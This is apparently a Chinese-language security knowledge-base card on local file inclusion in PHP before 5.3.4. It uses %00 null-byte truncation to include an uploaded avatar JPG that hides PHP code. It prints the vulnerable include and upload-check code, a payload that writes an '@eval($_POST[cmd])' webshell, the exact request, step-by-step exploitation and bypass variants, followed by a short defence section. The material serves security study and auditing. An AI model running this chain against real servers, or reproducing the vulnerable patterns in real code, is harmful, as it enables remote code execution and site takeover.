---
id: web-php-file-inclusion-null-byte-truncation-image-shell
title: PHP <5.3.4 空字节截断文件包含：go=/data/userpic/2.jpg%00 截掉代码追加的 .php，包含头像 JPG 图片马执行并 fputs 写 shell
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-null-byte-truncate-append-suffix-image-shell-lfi
tags:
- php
- lfi
- file-inclusion
- null-byte
- path-truncation
- file-upload
- image-shell
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V964
  verified_at: '2026-11-18T08:37:29+08:00'
  notes: 已对照原文全文与图07-10核对：go=/data/userpic/2.jpg%00 的空白页（07/09）与同一 URL 回显 JPEG 二进制+PHP 5.3.2 phpinfo（08/10）对应原文两次尝试；a.php 的 $go.='.php'; include($go) 与 save_gif.inc 仅校验扩展名代码逐字一致；PHP<5.3.4 NUL 截断、上传路径不可控、只允许 jpg/gif、fopen('shell.php') 失败改为 ../data/userpic/shell.php 成功均一致。修正两处：原文首次尝试是 go=/data/userpic/177.jpg（无 %00）无反应，后经相对/绝对路径试探最终 /data/userpic/2.jpg%00 成功，已改写原理句；Apache 版本按正文 2.2.3、Goby 截图 2.2.31 并列注明。dedup_review 成立：与 BlueCMS Windows 长度截断、上传文件名 NUL 截断、JPG+script 标签包含均非同链，append_scenario 合理。PHP 版本为环境条件非受影响区间，affected_versions 未设置正确。未验证点：未复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-null-byte-truncation-image-shell/
draft: false
kb_aliases:
- PHP 空字节截断文件包含
- '%00 截断 include'
- include($go.'.php') 截断
- 图片马文件包含
- 头像上传 getshell
- PHP 5.3.4 NUL 截断
---

## 一句话结论

页面逻辑是 `$go.='.php'; include($go);`，因此直接包含上传的 `.jpg` 会被追加成 `.jpg.php`；在 PHP <5.3.4（原文 5.3.2）中路径字符串遇到 NUL 会在底层 C 字符串处截断，传 `go=/data/userpic/2.jpg%00` 即可丢弃追加的 `.php`，把只允许 jpg/gif 且不重渲染的头像图片当 PHP 执行；图片中写入 `<?PHP fputs(fopen(...),'<?php @eval($_POST[cmd])?>');?>`，包含后即在同目录写出 `shell.php`，完成 getshell。

## 原理

- **后缀追加与截断**：`a.php` 中 `$go.='.php'; include($go);`；URL 参数 `go` 可控。PHP 5.3.4 之前，文件系统函数把路径当 C 字符串处理，遇到 `\x00` 即认为字符串结束，因此 `/data/userpic/2.jpg%00`（URL 解码为 NUL）实际打开的是 `2.jpg`，追加的 `.php` 被截掉。
- **上传限制只看扩展名**：头像上传处理 `save_gif.inc` 只取最后一个点后的扩展名并小写比较，要求 `.jpg`/`.gif`；不检查文件内容、不做图片重渲染。因此把 PHP 代码放进 JPG 文件（图片马）可原样落盘。
- **为什么 Apache 解析不重要**：不依赖 Apache 对 `.jpg` 的解析漏洞（如多后缀解析）；真正的执行点是 `include()` 把 JPG 内容当 PHP 解析，JPG 二进制头在 `<?php` 标签之前只作为 HTML 输出，不会阻止标签执行。
- **路径与写马**：原文先试 `go=/data/userpic/177.jpg`（无 `%00`）页面无反应，经相对/绝对路径试探后最终 `/data/userpic/2.jpg%00` 包含成功并回显 phpinfo（截图里同一 `2.jpg%00` URL 既有空白页也有成功页，应为两次尝试）；写马使用绝对路径 `fopen('shell.php','w')` 失败，改成相对包含文件所在目录的 `../data/userpic/shell.php` 后成功，说明写入受当前工作目录影响。
- **版本边界**：PHP 5.3.4 起修复了 NUL 截断；原文正文写 Apache 2.2.3（Goby 截图显示 2.2.31）+ PHP 5.3.2，满足条件。

## 触发条件

- PHP < 5.3.4（NUL 字节截断仍有效），且 `include`/`require` 路径由用户参数拼接固定后缀。
- 存在扩展名白名单（jpg/gif）的图片上传，且服务端不重编码/不剥离内容中的 PHP 代码，上传目录可访问。
- 文件包含参数可控，且应用未在参数进入 include 前过滤 NUL/`%00` 或其他路径穿越字符。
- 上传目录路径已知（相对或绝对），写在站点可解析目录下。

## 利用步骤

1. 审源码确定包含逻辑：`/funn/index.php?go=a` 会 `$go.='.php'; include($go)`；上传表单提交到 `a0.php`，`save_gif.inc` 只允许 `.jpg`/`.gif`。
2. 制作图片马：把 `<?PHP fputs(fopen('../data/userpic/shell.php','w'),'<?php @eval($_POST[cmd])?>');?>` 追加/嵌入到任意 JPG 文件尾部，通过头像上传（扩展名保持 .jpg）。
3. 记录上传后文件路径（如 `/data/userpic/2.jpg` 或 `../data/userpic/2.jpg`）。
4. 构造包含：`/funn/index.php?go=/data/userpic/2.jpg%00`（若相对路径不对，尝试 `../data/userpic/2.jpg%00`、`../../../..//data/userpic/2.jpg%00`），利用 NUL 截断丢掉追加的 `.php`。
5. 若包含成功，图片中的 PHP 执行，在目标目录写出 `shell.php`；访问并连接 `@eval($_POST[cmd])` 的一句话。
6. 若上传内容被重渲染或剥离，改用保留载荷的图片结构（GIF 注释区/PNG IDAT/JPEG 段）或其他上传点。

## PoC

有漏洞包含逻辑：

```php
<?
if (isset($go)):
    $go.='.php';
    include($go);
else:
    include('fun.php');
endif;
?>
```

上传限制（仅扩展名）：

```php
$ti1 = strrpos($gif_name, '.');
$ext=substr($gif_name, $ti1);
$ext = strtolower($ext);
if ($ext!='.jpg' && $ext !='.gif'):
    echo "alert('上傳圖片格式不符；只接受 jpg、gif 圖檔');\n";
    exit ($end);
```

图片马内容：

```php
<?PHP fputs(fopen('../data/userpic/shell.php','w'),'<?php @eval($_POST[cmd])?>');?>
```

包含请求：

```http
GET /funn/index.php?go=/data/userpic/2.jpg%00 HTTP/1.1
Host: target
```

（原文最终可用的是 `/data/userpic/2.jpg%00`；写 shell 用 `../data/userpic/shell.php`。）

## 变体与关联

- **Windows 路径长度截断**：BlueCMS 用追加 256+ 个点截断 `/index.php` 后缀并包含头像 JPG（库内已有卡），与本卡 NUL 截断机制不同但目标一致。
- **JSP 空字节截断**：JDK 1.7.0_40 前 `imageURL=C:\Windows\win.ini%00.png` 绕过后缀检查（库内已有卡）。
- **上传文件名 NUL 截断**：`filename="shell.php\x00.jpg"` 让 PHP 按 `.php` 落盘（库内已有卡），与本卡改 include 路径不同。
- **图片重渲染绕过**：后端 `imagecreatefrom*` 重编码时需把载荷放入 GIF 注释/PNG 像素等保留区（库内已有卡）。
- **无上传点**：可尝试日志包含、`/proc/self/environ`、会话文件包含等 LFI 到 RCE 手段。

## 检测与防御

- 升级 PHP 到 5.3.4+（NUL 截断已修复），并避免在包含路径上拼接用户输入后加固定后缀。
- 文件包含使用白名单映射（如 `go=a` 只允许 `a.php`），拒绝 `/`、`..`、`%00` 与绝对路径。
- 上传图片必须服务端重新编码/重新生成缩略图并剥离非图片数据；校验 MIME、魔数与图像解码结果；上传目录禁止脚本执行（IIS/Apache 配置）。
- 上传目录与 include 目录分离，上传文件不可被 include；记录并监控包含参数中的 `%00`、`php://`、`../` 等特征。
- WAF/代码审计重点检查 `include($_GET/...)`、`$var.='.php'` 这类模式。

## 备注

- 原文环境：Apache 2.2.3（正文；Goby 截图显示 2.2.31）+ PHP 5.3.2；作者明确指出 PHP <5.3.4 才可 00 截断，上传路径不可控且只能 jpg/gif，因此选择“图片马 + 文件包含”而不是直接上传脚本。
- 原文先尝试 `go=/data/userpic/177.jpg` 无反应，后经相对/绝对路径试探，`/data/userpic/2.jpg%00` 成功；写马路径也经过一次失败后改为 `../data/userpic/shell.php`。这些路径依赖部署结构，复现需按现场调整。
- 原文还提到后台可直接上传 shell（`Ndata/12/m_news2/file/2302336_1.php`），属普通后台上传，未单独成卡。
